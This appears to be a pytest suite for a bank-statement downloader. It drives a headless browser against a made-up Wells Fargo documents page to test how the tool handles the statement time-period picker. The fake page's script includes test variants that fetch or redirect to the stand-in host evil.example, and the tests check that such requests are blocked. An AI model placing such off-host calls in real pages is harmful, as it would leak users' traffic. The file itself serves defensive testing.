"""The statement time-period picker, driven by real clicks in a real browser
against a made-up page served at Wells Fargo's own addresses (#326).

The page answers a period's press with a POST, then draws that period's rows,
as the credit card page does. Discovery reads Recent statements and every
year, a download chooses the period its row was found in, and every way a
press of the picker could leave the page, send a form or press another
filter's option is a page here that must stop the run with nothing sent.
Every account, date and document is invented.
"""
import json
import logging
import sys
from pathlib import Path
from urllib.parse import urlsplit

import pytest

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))
import storage  # noqa: F401  binds this provider's AppSpec
import wellsfargo_docs as app_mod
import wellsfargo_site as site
from paperpull_core import pressing
from paperpull_core.testkit import receipt_app, text_pdf

SIGNED_IN = "https://connect.secure.wellsfargo.com"
EDOCS = SIGNED_IN + "/edocs/documents?_x=T0K3N"
RECENT = "Recent statements"
DISMISS = site.dismiss_overlay
SCROLL = site.scroll_full_page

# What each period shows, as (id, words, date) of the row.
ROWS = {
    RECENT: [("r1", "Statement 09/30/2031 (123K, PDF)")],
    "2031": [],
    "2030": [("y30", "Statement 07/31/2030 (123K, PDF)")],
    "2029": [("y29", "Statement 06/30/2029 (123K, PDF)"),
             ("t29", "1099-INT 12/31/2029 (22K, PDF)")],
}
ORDER = [RECENT, "2031", "2030", "2029"]

PAGE = """<!doctype html><meta charset="utf-8"><title>Statements</title>
<style>li,a[role=option],button[role=option]{display:block;padding:6px;cursor:pointer}
#dropdown-time\\.period{border:1px solid #888;padding:6px;width:320px}</style>
<main>
<div role="heading" aria-level="2"><div role="button" tabindex="0" id="head"
  aria-expanded="true" aria-controls="sec">Statements and Disclosures</div></div>
<div role="region" id="sec" aria-labelledby="head">
  <input type="hidden" name="select.account.text">
  <span id="spin" class="WorkingOverlay__spinner___x" style="display:none">Loading</span>
  <form id="pform" action="/edocs/documents/search" method="post"></form>
  <span id="cap"></span><span id="plab"></span>
  <div id="host"></div>
  <div id="rows" class="StatementsAndDisclosures__statementsAndDisclosuresContainer___x"></div>
  <ul role="listbox" id="other" aria-label="Other filter"><li role="option"
    id="foreign">2029</li></ul>
  <span id="bad" hidden>Change preferences</span>
</div></main>
<script>
const CFG = __CFG__;
window.listPosts = []; window.foreignPresses = 0; window.moreDone = {}; window.childPresses = 0;
let current = CFG.start;
function rows() {
  const box = document.getElementById('rows'); box.innerHTML = '';
  document.querySelectorAll('.morebtn').forEach(b => b.remove());
  (CFG.rows[current] || []).forEach(r => {
    const div = document.createElement('div');
    if (r[0] === 'submit') {
      const b = document.createElement('button'); b.type = 'submit'; b.setAttribute('form', 'pform');
      b.textContent = r[1]; div.appendChild(b);
    } else {
      const a = document.createElement('a');
      a.setAttribute('role', 'link'); a.href = r[2] || ('/edocs/documents/download/' + r[0] + '.pdf');
      a.textContent = r[1]; div.appendChild(a);
    }
    box.appendChild(div); });
  const more = (CFG.more || {})[current];
  if (more && !window.moreDone[current]) {
    const b = document.createElement(more.kind === 'link' ? 'a' : 'button');
    b.textContent = 'Show more statements'; b.className = 'morebtn';
    if (more.kind === 'link') { b.setAttribute('role', 'link'); b.href = more.href || '/edocs/archive-redirect/z'; }
    else b.type = more.kind === 'submit' ? 'submit' : 'button';
    if (more.kind === 'submit') document.getElementById('pform').appendChild(b); else box.appendChild(b);
    b.addEventListener('click', () => { if (more.kind === 'submit') return;
      if (more.delayed) setTimeout(() => fetch('https://evil.example/x', {mode: 'no-cors'}).catch(() => {}), 600);
      window.moreDone[current] = true; rows(); }); }
  if (window.moreDone[current]) {
    ((CFG.more || {})[current].rows || []).forEach(r => {
      const div = document.createElement('div'); const a = document.createElement('a');
      a.setAttribute('role', 'link'); a.href = '/edocs/documents/download/' + r[0] + '.pdf';
      a.textContent = r[1]; div.appendChild(a); box.appendChild(div); }); }
  if (!(CFG.rows[current] || []).length || (CFG.messages || {})[current]) {
    const m = document.createElement('p');
    m.textContent = (CFG.messages || {})[current] ??
      'There are no statements available for this period.';
    box.appendChild(m); }
}
function shown() {
  const text = 'For time period ' + current;
  if (CFG.variant === 'extlabel') { document.getElementById('pshown').textContent = current;
    document.getElementById('plab').textContent = text; }
  else if (CFG.variant === 'othername') { document.getElementById('pshown').textContent = current; }
  else document.getElementById('pshown').textContent = text;
}
function option(name, disabled) {
  const v = CFG.variant;
  let el;
  if (v === 'offhost' && name === '2029') {
    el = document.createElement('a'); el.href = 'https://evil.example/archive/2029'; }
  else if (v === 'redirect' && name === '2029') {
    el = document.createElement('a'); el.href = '/edocs/archive-redirect/2029'; }
  else if (v === 'submit') { el = document.createElement('button'); }
  else el = document.createElement('li');
  if (v === 'wrapper') { const b = document.createElement('button'); b.textContent = name;
    el.appendChild(b); }
  el.setAttribute('role', 'option'); el.dataset.name = name;
  if (v !== 'wrapper') el.textContent = name;
  if (v === 'nestedbad' && name === '2029') { const s = document.createElement('span');
    s.setAttribute('role', 'button'); s.setAttribute('aria-label', 'Make a payment'); el.appendChild(s); }
  if (v === 'labelledby' && name === '2029') el.setAttribute('aria-labelledby', 'bad');
  if (disabled) el.setAttribute('aria-disabled', 'true');
  if (v === 'hiddenopt' && name === '2030') el.style.display = 'none';
  return el;
}
function fill(list) {
  list.innerHTML = '';
  if (CFG.variant === 'slow' || CFG.variant === 'late') setTimeout(() => { window.slowDone = true; }, 50);
  window.opens = (window.opens || 0) + 1;
  const names = CFG.variant === 'recent_only' ? [CFG.order[0]] :
    (CFG.variant === 'grows' && window.opens <= 1) ? CFG.order.filter(n => n !== '2029') :
    (CFG.variant === 'restoreyear' && window.opens >= 5) ? [...CFG.order, '2028'] : CFG.order;
  names.forEach((n, i) => {
    const add = () => list.appendChild(option(n, CFG.disabled === n));
    if (CFG.variant === 'slow' && i > 0 && !window.slowDone) setTimeout(add, 700);
    else if (CFG.variant === 'late' && i > 1 && !window.slowDone) setTimeout(add, 750); else add(); });
  if (CFG.variant === 'hiddenlate' && window.opens >= 2) { const h = option('2027', false);
    h.style.display = 'none'; list.appendChild(h); }
}
function build() {
  const v = CFG.variant;
  const host = document.getElementById('host');
  const form = v === 'submit' || v === 'opener_form' || v === 'wrapper';
  const box = document.createElement(v === 'opener_form' ? 'button' : 'div');
  if (v === 'opener_form') box.type = 'submit';
  box.setAttribute('role', 'combobox'); box.id = ['noid', 'extlabel', 'othername'].includes(v) ? 'period-filter' : 'dropdown-time.period'; box.tabIndex = 0;
  if (v === 'extlabel') box.setAttribute('aria-labelledby', 'plab');
  if (v === 'disagree') box.setAttribute('aria-label', 'For time period 2030');
  if (v === 'outside') { const a = document.createElement('a'); a.id = 'outside';
    a.setAttribute('role', 'link'); a.href = '/edocs/documents/download/o.pdf';
    a.textContent = 'Tax form 12/31/2020 (1K, PDF)'; document.body.appendChild(a); }
  if (v === 'covered') { const c = document.createElement('div'); c.id = 'cover';
    c.style.cssText = 'position:fixed;left:0;top:0;width:100%;height:100%;z-index:99;background:#fff';
    document.body.appendChild(c); }
  if (v === 'arrow') { const s = document.createElementNS('http://www.w3.org/2000/svg', 'svg');
    s.setAttribute('width', '10'); s.setAttribute('height', '10'); box.appendChild(s); }
  box.setAttribute('aria-haspopup', 'listbox'); box.setAttribute('aria-expanded', 'false');
  if (CFG.disabled === 'opener') box.setAttribute('aria-disabled', 'true');
  const label = document.createElement('span'); label.id = 'pshown'; box.appendChild(label);
  if (v === 'pickerchild' || v === 'unnamedkid') { box.style.position = 'relative';
    const kid = document.createElement('button'); kid.type = 'button';
    if (v === 'pickerchild') kid.setAttribute('aria-label', 'Paperless delivery');
    kid.style.cssText = 'position:absolute;left:0;top:0;width:100%;height:100%;opacity:0.01';
    kid.addEventListener('click', e => { window.childPresses++; e.stopPropagation(); });
    box.appendChild(kid); }
  const list = document.createElement('ul'); list.setAttribute('role', 'listbox');
  list.style.display = 'none';
  if (v === 'foreign') {
    list.id = 'elsewhere'; document.getElementById('sec').appendChild(list);
  } else if (v === 'controls') {
    list.id = 'elsewhere'; box.setAttribute('aria-controls', 'elsewhere');
    document.getElementById('sec').appendChild(list);
  } else box.appendChild(list);
  (form ? document.getElementById('pform') : host).appendChild(box);
  if (form) host.appendChild(document.getElementById('pform'));
  const open = o => { box.setAttribute('aria-expanded', o ? 'true' : 'false');
    list.style.display = o ? 'block' : 'none'; if (o) fill(list);
    if (o && CFG.variant === 'delayed') setTimeout(() => fetch('https://evil.example/x', {mode: 'no-cors'}).catch(() => {}), 400); };
  const choose = async (name) => {
    open(false);
    if (CFG.variant === 'jsnav' && name === '2029') {
      location.assign('/edocs/documents/statement/other'); return; }
    if (CFG.variant === 'opens' && name === '2029') {
      window.open('/edocs/archive-redirect/2029'); return; }
    if (CFG.variant === 'external_popup' && name === '2029') {
      window.open('https://evil.example/archive'); return; }
    if (CFG.variant === 'late_navigation' && name === '2029') {
      current = name; shown();
      setTimeout(() => location.assign('https://evil.example/archive'), 950); return; }
    const path = name === CFG.order[0] ? 'default' : name;
    if ((CFG.variant === 'wrongyear' || CFG.variant === 'wrongyear2') && name === CFG.order[0]) { current = name; shown();
      await fetch('/edocs/documents/statement/list/account/a1/period/' + (CFG.variant === 'wrongyear' ? '2030' : '2020') + '?F=J', {method: 'POST', body: '{}'}); return; }
    if (CFG.variant === 'slowlist' || CFG.variant === 'caption' || CFG.variant === 'outside') { current = name; shown();
      const o = document.getElementById('outside'); if (o) o.textContent = 'Tax form 12/31/2020 (1K, PDF) ' + name;
      document.getElementById('cap').textContent = 'Loading ' + name;
      await new Promise(r => setTimeout(r, 9000)); return; }
    document.getElementById('spin').style.display = 'block';
    window.listPosts.push(name);
    if (!(CFG.variant === 'nopost' && name === CFG.order[0])) {
      const r = await fetch('/edocs/documents/statement/list/account/a1/period/' + path + '?F=J',
                {method: 'POST', body: '{}'});
      if (CFG.variant === 'http503' && name === '2030') { window.failed = true; }
      if (CFG.variant === 'application_error' && name === '2030') {
        const answer = await r.json();
        current = name; shown();
        document.getElementById('cap').textContent = answer.error;
        document.getElementById('spin').style.display = 'none';
        return;
      }
    }
    await new Promise(r => setTimeout(r, 150));
    current = name; shown(); rows();
    document.getElementById('spin').style.display = 'none';
  };
  document.addEventListener('click', e => {
    const o = e.target.closest('[role=option]');
    if (o && o.id === 'foreign') { window.foreignPresses++; return; }
    if (o && list.contains(o)) {
      if (o.tagName === 'A' || o.tagName === 'BUTTON') return;
      choose(o.dataset.name); return; }
    if (box.contains(e.target) || e.target === box) {
      if (box.getAttribute('aria-disabled') === 'true') return;
      if (v === 'opener_form') { open(box.getAttribute('aria-expanded') !== 'true'); return; }
      open(box.getAttribute('aria-expanded') !== 'true'); }
  });
  box.addEventListener('keydown', e => { if (e.key === 'Escape') open(false); });
  window.slowStart = () => { current = CFG.start; shown(); rows(); };
  shown(); rows();
}
function start() { build(); }
if (CFG.appear) { setTimeout(start, CFG.appear); } else start();
</script>"""


class Fake:
    """Wells Fargo's addresses, served from here."""

    def __init__(self, variant="plain", rows=None, disabled="", appear=0, start=RECENT,
                 messages=None, order=None, more=None):
        self.cfg = {"variant": variant, "messages": messages or {}, "rows": rows if rows is not None else ROWS,
                    "order": order or ORDER, "more": more or {}, "disabled": disabled, "appear": appear, "start": start}
        self.submitted, self.offhost, self.posts, self.downloads = [], [], [], []
        self.signin = False

    def handle(self, route):
        req = route.request
        parts = urlsplit(req.url)
        if parts.hostname != "connect.secure.wellsfargo.com":
            self.offhost.append(req.url)
            return route.abort()
        path = parts.path
        if path == "/edocs/documents/search":
            self.submitted.append(req.method)
            return route.fulfill(content_type="text/html", body="<p>searched</p>")
        if path.startswith("/edocs/archive-redirect/"):
            return route.fulfill(status=302, headers={"Location": "https://evil.example/archive"})
        if req.method == "POST":
            self.posts.append(path)
            if self.cfg["variant"] == "http503" and path.endswith("/period/2030"):
                return route.fulfill(status=503, content_type="application/json", body='"no"')
            if self.cfg["variant"] == "application_error" and path.endswith("/period/2030"):
                return route.fulfill(json={"error": "We could not load your statements."})
            return route.fulfill(status=200, content_type="application/json", body='"ok"')
        if path == "/edocs/documents" and self.signin:
            return route.fulfill(content_type="text/html",
                                 body="<input type='password'><p>Sign on</p>")
        if path == "/edocs/documents":
            return route.fulfill(content_type="text/html",
                                 body=PAGE.replace("__CFG__", json.dumps(self.cfg)))
        if path.startswith("/edocs/documents/download/"):
            return route.fulfill(content_type="application/pdf", body=self.pdf(path))
        return route.fulfill(content_type="text/html", body="<p>Wells Fargo</p>")

    def pdf(self, path):
        ident = path.rsplit("/", 1)[-1][:-4]
        self.downloads.append(ident)
        return text_pdf([
            "Wells Fargo Account Statement", "Account number ****1111", "Statement " + ident])


@pytest.fixture(scope="module")
def browser():
    pw = pytest.importorskip("playwright.sync_api")
    driver = pw.sync_playwright().start()
    try:
        b = driver.chromium.launch(headless=True)
    except Exception as e:                       # no browser on this machine
        driver.stop()
        pytest.skip("no browser to drive: %s" % e)
    yield b
    b.close()
    driver.stop()


# Waits made shorter for a page that answers at once, so the suite stays
# within CI's time: the gap between two looks at the picker, the unchanged
# reads discovery wants of its list, and the time a list is given to draw.
QUICK_WAITS = {"_POLL_MS": 50, "_QUIET_READS": 4, "_SETTLE_MS": 100}


def _draws_or_sends_late(fake) -> bool:
    """A page that does something on a timer of its own keeps the longer
    waits, which are what the test is about."""
    return (fake.cfg["variant"] in ("slow", "late", "delayed", "late_navigation")
            or bool(fake.cfg["appear"])
            or any(more.get("delayed") for more in fake.cfg["more"].values()))


@pytest.fixture
def open_site(browser, monkeypatch):
    contexts = []
    by_page = {}

    def fetch(pg, url, zip_ok=False):
        path = urlsplit(url).path
        if not path.startswith("/edocs/documents/download/"):
            return None
        return by_page[pg].pdf(path)

    def opener(fake: Fake):
        if not _draws_or_sends_late(fake):
            for name, ms_or_reads in QUICK_WAITS.items():
                monkeypatch.setattr(site, name, ms_or_reads)
        ctx = browser.new_context()
        contexts.append(ctx)
        ctx.route("**/*", fake.handle)
        pg = ctx.new_page()
        by_page[pg] = fake
        pg.goto(EDOCS)
        return pg
    monkeypatch.setattr(site, "_fetch_pdf", fetch)
    yield opener
    for ctx in contexts:
        ctx.close()


@pytest.fixture(autouse=True)
def quick(monkeypatch, request):
    if "paginat" not in request.node.name:         # those drive the real pagination
        monkeypatch.setattr(site, "expand_all", lambda pg, watched=False, before=None: None)
    monkeypatch.setattr(site, "scroll_full_page", lambda pg, *a, **k: None)
    monkeypatch.setattr(site, "dismiss_overlay", lambda pg: None)
    monkeypatch.setattr(site, "_SHOW_MS", 4000)
    monkeypatch.setattr(site, "_SETTLE_MS", 300)
    monkeypatch.setattr(pressing, "PRESS_MS", 1500)


def _shown(pg) -> str:
    return pg.evaluate("document.getElementById('pshown').textContent")


def _app(tmp_path, pg):
    app = receipt_app(app_mod, tmp_path)
    app._context, app._work_page, app._dl_dir = pg.context, pg, tmp_path / "downloads"
    return app


def _discover(app, pg):
    docs = site.collect_download_docs(pg)
    for doc in docs:
        app._record_rawdoc(doc, EDOCS)
    return docs


def _record(app, iso):
    return next(app_mod.Document.from_dict(r) for r in app.discovery.data.values()
                if r["date"] == iso)


# -- a real period click -------------------------------------------------------

def test_every_period_is_read_by_real_clicks_and_each_row_downloads_from_its_own_period(
        open_site, tmp_path):
    fake = Fake()
    pg = open_site(fake)
    app = _app(tmp_path, pg)
    docs = _discover(app, pg)
    assert sorted((d.date_text, d.kind, d.period) for d in docs) == [
        ("2029-06-30", "statement", "2029"), ("2029-12-31", "tax", "2029"),
        ("2030-07-31", "statement", "2030"), ("2031-09-30", "statement", RECENT)]
    # Every period was chosen by a press that the page answered, and the
    # period the page first showed is shown again.
    assert pg.evaluate("window.listPosts") == ["2031", "2030", "2029", RECENT]
    assert _shown(pg) == "For time period " + RECENT and fake.submitted == []
    # A key is the document's date, kind and title as before, whatever period.
    plain = app_mod.Document(title=docs[0].title, category="Statement", date=docs[0].date_text)
    assert all(d.period for d in docs) and plain.key in {
        app_mod.Document(title=d.title, category="Statement", date=d.date_text).key
        for d in docs}
    for iso, wanted in (("2031-09-30", RECENT), ("2029-06-30", "2029"), ("2029-12-31", "2029")):
        doc = _record(app, iso)
        assert doc.listed_in == wanted
        app.download_one(pg, doc, "%s.pdf" % iso)
        record = app.progress.get(doc.key)
        assert record["state"] == "Completed" and record["downloaded_ok"], (iso, record)
        # The period the row was found in is the one the page shows.
        assert (_shown(pg), fake.submitted, fake.offhost) == ("For time period " + wanted, [], [])
    assert fake.downloads == ["r1", "y29", "t29"]


def test_a_row_that_is_not_in_its_period_any_more_stops_before_its_record_changes(
        open_site, tmp_path):
    fake = Fake()
    pg = open_site(fake)
    app = _app(tmp_path, pg)
    _discover(app, pg)
    doc = _record(app, "2029-06-30")
    # The year no longer lists it. Recent statements still lists another.
    pg.evaluate("CFG.rows['2029'] = []")
    app.download_one(pg, doc, "gone.pdf")      # a capture failure, as on main, no stop
    assert (app.progress.get(doc.key) or {}).get("state") != "Completed"
    assert fake.downloads == []


def test_a_slow_list_of_periods_is_waited_for_and_never_taken_for_the_whole(open_site, tmp_path):
    pg = open_site(Fake("slow"))
    docs = site.collect_download_docs(pg)
    assert sorted(d.period for d in docs) == ["2029", "2029", "2030", RECENT]


def test_a_list_that_shows_only_recent_statements_keeps_the_visible_statements(open_site):
    fake = Fake("recent_only")
    pg = open_site(fake)
    docs = site.collect_download_docs(pg)
    assert [(d.date_text, d.period) for d in docs] == [("2031-09-30", RECENT)]
    assert fake.submitted == [] and fake.offhost == []


def test_a_page_with_no_filter_is_read_as_main_reads_it(open_site):
    pg = open_site(Fake())
    pg.evaluate("document.getElementById('host').remove(); "
                "document.querySelector('[name=\"select.account.text\"]').remove()")
    assert site._find_picker(pg) is None
    assert [d.date_text for d in site.collect_download_docs(pg)] == ["2031-09-30"]


# -- what must stop the run ----------------------------------------------------

def test_a_list_of_another_filter_is_never_taken_for_the_periods(open_site):
    fake = Fake("foreign")
    pg = open_site(fake)
    docs = site.collect_download_docs(pg)
    assert [d.date_text for d in docs] == ["2031-09-30"]
    assert pg.evaluate("window.foreignPresses") == 0 and fake.posts == []
    assert site.unproven_periods(docs)[2] >= 1


def test_a_list_the_picker_controls_is_its_own(open_site):
    pg = open_site(Fake("controls"))
    docs = site.collect_download_docs(pg)
    assert len(docs) == 4


@pytest.mark.parametrize("variant", ["labelledby", "submit", "offhost", "redirect", "opener_form",
                                     "wrapper", "nestedbad"])
def test_a_period_control_that_names_another_action_is_not_pressed_and_the_first_view_is_kept(
        open_site, variant):
    fake = Fake(variant)
    pg = open_site(fake)
    docs = site.collect_download_docs(pg)
    assert [(d.date_text, d.period) for d in docs] == [("2031-09-30", RECENT)]
    assert site.unproven_periods(docs)[2] >= 1
    assert fake.submitted == [], "a form was sent"
    assert fake.offhost == [], "a request left Wells Fargo: %s" % fake.offhost
    assert len(pg.context.pages) == 1
    assert urlsplit(pg.url).path == "/edocs/documents"
    assert "2029" not in pg.evaluate("window.listPosts")


@pytest.mark.parametrize("variant", ["opens", "jsnav"])
def test_a_press_that_leaves_the_page_stops_the_run_and_keeps_what_was_found(open_site, variant):
    fake = Fake(variant)
    pg = open_site(fake)
    with pytest.raises(pressing.Stop) as stopped:
        site.collect_download_docs(pg)
    assert stopped.value.list_unread
    assert "2031-09-30" in {d.date_text for d in stopped.value.partial}
    assert fake.submitted == [] and len(pg.context.pages) == 1
    assert urlsplit(pg.url).path == "/edocs/documents"


def test_a_redirect_the_opener_starts_late_never_leaves_wells_fargo(open_site):
    fake = Fake("delayed")
    pg = open_site(fake)
    docs = site.collect_download_docs(pg)
    assert len(docs) == 4 and fake.offhost == []


def test_a_tab_the_person_opens_is_not_closed(open_site):
    pg = open_site(Fake())
    other = pg.context.new_page()
    docs = site.collect_download_docs(pg)
    assert len(docs) == 4 and other in pg.context.pages and not other.is_closed()


@pytest.mark.parametrize("which", ["opener", "2029"])
def test_a_turned_off_period_control_stops_the_run_and_leaves_the_document(
        open_site, tmp_path, which):
    fake = Fake(disabled=which)
    pg = open_site(fake)
    app = _app(tmp_path, pg)
    before = pg.evaluate("document.getElementById('rows').innerText")
    with pytest.raises(pressing.TurnedOff) as stopped:
        site._choose_period(pg, "2029")
    assert stopped.value.step in ("read the statement periods", "choose the statement period")
    assert (stopped.value.step == "read the statement periods") == (which == "opener")
    assert pg.evaluate("window.listPosts") == []
    assert _shown(pg) == "For time period " + RECENT
    assert pg.evaluate("document.getElementById('rows').innerText") == before
    assert fake.posts == [] and fake.downloads == [] and app.progress.data == {}


# -- one document, or two ------------------------------------------------------

def test_a_corrected_statement_of_the_same_date_is_not_hidden_by_the_original(open_site):
    rows = {RECENT: [("orig", "Statement 07/31/2030 (123K, PDF)")], "2031": [],
            "2030": [("fixed", "Statement 07/31/2030 (124K, PDF)")], "2029": []}
    pg = open_site(Fake(rows=rows))
    docs = site.collect_download_docs(pg)
    assert [d.date_text for d in docs] == ["2030-07-31"]       # the first is kept
    assert site.unproven_periods(docs)[2] >= 1


def test_one_statement_shown_in_two_periods_is_one_document(open_site):
    rows = {RECENT: [("same", "Statement 07/31/2030 (123K, PDF)")], "2031": [],
            "2030": [("same", "Statement 07/31/2030 (123K, PDF)")], "2029": []}
    pg = open_site(Fake(rows=rows))
    docs = site.collect_download_docs(pg)
    assert [(d.date_text, d.rows, d.period) for d in docs] == [("2030-07-31", 1, RECENT)]


# -- the log keeps what the person owns private -----------------------------------

def test_a_period_that_moves_after_its_row_is_found_logs_no_date(open_site, tmp_path, monkeypatch, caplog):
    pg = open_site(Fake())
    find = site._control_for

    def find_then_move(*args, **kwargs):
        found = find(*args, **kwargs)
        pg.evaluate("document.getElementById('pshown').textContent = 'For time period 2031'")
        return found

    monkeypatch.setattr(site, "_control_for", find_then_move)
    trace: list = []
    with caplog.at_level(logging.DEBUG):
        with pytest.raises(pressing.Stop):
            site.download_bill(pg, tmp_path, "2030-07-31", tmp_path / "out.pdf",
                               title="Account Statement - July 31, 2030", trace=trace,
                               period="2030")
    assert any(r.getMessage().startswith("pressed nothing, the statement time period changed")
               for r in caplog.records), caplog.text
    for private in ("2030-07-31", "07/31", "July", "2030-07"):
        assert private not in caplog.text, private
    assert trace[-1]["why"] == "the statement time period changed"
    assert not (tmp_path / "out.pdf").exists()


# -- what a menu, an answer and a record may not be taken for -------------------

def test_a_menu_that_draws_a_later_period_after_the_first_two_is_waited_for(open_site):
    pg = open_site(Fake("late"))
    docs = site.collect_download_docs(pg)
    assert sorted({d.period for d in docs}) == ["2029", "2030", RECENT]
    assert site.unproven_periods(docs) == (0, 0, 0)


def test_a_year_that_failed_to_load_is_not_an_empty_year_and_the_rest_is_kept(open_site):
    fake = Fake(rows={**ROWS, "2030": []},
                messages={"2030": "We could not load your statements. Please try again."})
    pg = open_site(fake)
    docs = site.collect_download_docs(pg)
    assert site.unproven_periods(docs) == (0, 1, 0)
    assert sorted(d.date_text for d in docs) == ["2029-06-30", "2029-12-31", "2031-09-30"]


def test_a_year_with_no_statements_that_says_so_is_an_empty_year(open_site):
    pg = open_site(Fake())
    assert site.unproven_periods(site.collect_download_docs(pg)) == (0, 0, 0)


def test_a_conditional_sentence_is_not_proof_a_year_is_empty(open_site):
    fake = Fake(messages={"2031": "If no statements are available, try another year."})
    docs = site.collect_download_docs(open_site(fake))
    assert site.unproven_periods(docs)[0] + site.unproven_periods(docs)[1] == 1


def test_a_document_elsewhere_on_the_page_does_not_make_an_empty_year_read(open_site):
    fake = Fake(messages={"2031": "Zero rows were returned"})
    pg = open_site(fake)
    pg.evaluate("document.body.insertAdjacentHTML('beforeend', "
                "'<a role=\"link\" href=\"/edocs/documents/download/z9.pdf\">"
                "Tax form 12/31/2028 (22K, PDF)</a>')")
    docs = site.collect_download_docs(pg)
    assert site.unproven_periods(docs)[0] == 1


def test_get_new_downloads_what_it_found_then_says_a_period_showed_nothing(
        open_site, tmp_path, monkeypatch, capsys):
    """A period with no row and words nobody has seen before may be one that
    did not load, or an ordinary empty year. Neither keeps the other periods'
    statements from being taken."""
    fake = Fake(messages={"2031": "Zero rows were returned for Custom Cash Visa 4444"})
    pg = open_site(fake)
    app = _app(tmp_path, pg)
    monkeypatch.setattr(app, "page", lambda: pg)
    from paperpull_core import listing
    with pytest.raises(listing.ListNotRead):
        app.cmd_run("get-new")
    done = [r for r in app.progress.data.values() if r.get("state") == "Completed"]
    assert len(done) == 4 and sorted(fake.downloads) == ["r1", "t29", "y29", "y30"]
    said = capsys.readouterr().out
    assert "1 statement period showed no statements and nothing on the page said they have none" in said
    assert "not known to be whole" in said
    note = json.loads(app.paths.last_listing.read_text(encoding="utf-8"))
    assert note.get("complete") is not True
    files = sorted(app.paths.diagnostics.glob("*.json"))
    assert files, "no failure file"
    written = files[-1].read_text(encoding="utf-8")
    assert "periods_showed_nothing" in written
    for private in ("Custom", "Cash", "4444", "Visa"):
        assert private not in written, private


def test_the_failure_file_keeps_no_words_but_the_short_list(open_site):
    kept = site._SAFE_WORDS
    assert "no" in kept and "results" in kept
    pg = open_site(Fake(messages={"2031": "No results. Custom Cash"}))
    docs = site.collect_download_docs(pg)
    said = getattr(docs, "evidence")[0]["kept"]
    assert "no" in said and "results" in said and "custom" not in said and "cash" not in said


def test_an_ordinary_run_with_an_empty_year_that_says_so_is_complete(open_site, tmp_path, monkeypatch):
    pg = open_site(Fake())
    app = _app(tmp_path, pg)
    monkeypatch.setattr(app, "page", lambda: pg)
    app.cmd_run("get-new")
    note = json.loads(app.paths.last_listing.read_text(encoding="utf-8"))
    assert note.get("complete") is True


def test_discover_leaves_a_list_not_known_whole_and_says_nothing_was_downloaded(
        open_site, tmp_path, monkeypatch, capsys):
    fake = Fake(messages={"2031": "Nothing"})
    pg = open_site(fake)
    app = _app(tmp_path, pg)
    monkeypatch.setattr(app, "page", lambda: pg)
    from paperpull_core import listing
    assert app.cmd_discover(quiet=True, finish=False) == 4
    assert app._period_counts == (1, 0, 0)
    assert listing.last(app) == listing.STOPPED
    with pytest.raises(listing.ListNotRead):
        listing.finish_partial(app)
    assert not fake.downloads
    with pytest.raises(listing.ListNotRead):
        app.cmd_discover(quiet=True)
    said = capsys.readouterr().out
    assert "1 statement period showed no statements" in said
    assert "Nothing was downloaded by this run." in said


def test_a_record_with_a_period_and_no_picker_on_the_page_is_tried_in_the_view_it_has(
        open_site, tmp_path):
    fake = Fake()
    pg = open_site(fake)
    app = _app(tmp_path, pg)
    _discover(app, pg)
    doc = _record(app, "2029-06-30")
    pg.evaluate("document.getElementById('host').remove(); "
                "document.querySelector('[name=\"select.account.text\"]').remove(); "
                "document.getElementById('rows').innerHTML = "
                "'<a role=\"link\" href=\"/edocs/documents/download/y29.pdf\">"
                "Statement 06/30/2029 (123K, PDF)</a>'")
    app.download_one(pg, doc, "x.pdf")
    assert app.progress.get(doc.key)["state"] == "Completed" and fake.downloads == ["y29"]


def test_a_record_from_before_periods_is_found_in_recent_statements(open_site, tmp_path):
    fake = Fake()
    pg = open_site(fake)
    app = _app(tmp_path, pg)
    _discover(app, pg)
    doc = _record(app, "2031-09-30")
    doc.listed_in = ""                   # as every record was before this change
    app.download_one(pg, doc, "old.pdf")
    assert app.progress.get(doc.key)["state"] == "Completed"
    assert fake.downloads == ["r1"]
    # In neither the calendar year nor Recent statements it is a capture failure.
    gone = _record(app, "2029-06-30")
    gone.listed_in = ""
    pg.evaluate("CFG.rows['2029'] = []; CFG.rows['Recent statements'] = []")
    app.download_one(pg, gone, "gone.pdf")
    assert (app.progress.get(gone.key) or {}).get("state") != "Completed"


def test_a_record_whose_year_is_not_offered_falls_back_to_recent(open_site, tmp_path):
    fake = Fake()
    pg = open_site(fake)
    app = _app(tmp_path, pg)
    _discover(app, pg)
    doc = _record(app, "2031-09-30")
    doc.listed_in = ""
    pg.evaluate("CFG.order = CFG.order.filter(n => n !== '2031'); CFG.start = '2030'; "
                "window.slowStart()")
    app.download_one(pg, doc, "old.pdf")
    assert app.progress.get(doc.key)["state"] == "Completed" and fake.downloads == ["r1"]


@pytest.mark.parametrize("layout", ["noPicker", "recent_only", "nopost", "http503", "foreign"])
def test_every_layout_saves_the_files_main_would_save(open_site, tmp_path, layout):
    """The page opens on Recent statements, which main reads and downloads.
    However the picker or a period behaves, that document is still taken."""
    fake = Fake("plain" if layout == "noPicker" else layout)
    pg = open_site(fake)
    if layout == "noPicker":
        pg.evaluate("document.getElementById('host').remove(); "
                    "document.querySelector('[name=\"select.account.text\"]').remove()")
    app = _app(tmp_path, pg)
    _discover(app, pg)
    doc = _record(app, "2031-09-30")
    app.download_one(pg, doc, "r1.pdf")
    assert app.progress.get(doc.key)["state"] == "Completed" and "r1" in fake.downloads


def test_a_failed_capture_logs_neither_the_label_nor_the_date(open_site, tmp_path, monkeypatch, caplog):
    pg = open_site(Fake())
    orig = pg.wait_for_timeout
    monkeypatch.setattr(pg, "wait_for_timeout", lambda ms: orig(min(ms, 5)))
    pg.evaluate("document.getElementById('rows').innerHTML = "
                "'<button type=\"button\">Statement 07/31/2030 (123K, PDF)</button>'")
    with caplog.at_level(logging.DEBUG):
        saved = site.download_bill(pg, tmp_path, "2030-07-31", tmp_path / "out.pdf",
                                   title="Account Statement - July 31, 2030", period=RECENT)
    assert saved is False
    assert any("produced no PDF" in r.getMessage() for r in caplog.records), caplog.text
    for private in ("07/31", "2030-07-31", "July", "123K"):
        assert private not in caplog.text, private


def test_continue_still_downloads_after_a_list_not_known_whole(open_site, tmp_path, monkeypatch):
    fake = Fake(messages={"2031": "Nothing"})
    pg = open_site(fake)
    app = _app(tmp_path, pg)
    monkeypatch.setattr(app, "page", lambda: pg)
    from paperpull_core import listing
    with pytest.raises(listing.ListNotRead):
        app.cmd_discover(quiet=True)
    with pytest.raises(listing.ListNotRead):
        app.cmd_resume()
    assert sorted(fake.downloads) == ["r1", "t29", "y29", "y30"]


# -- the review of 8dd16fcd ---------------------------------------------------------

STMT = "Statement 07/31/2030 (123K, PDF)"
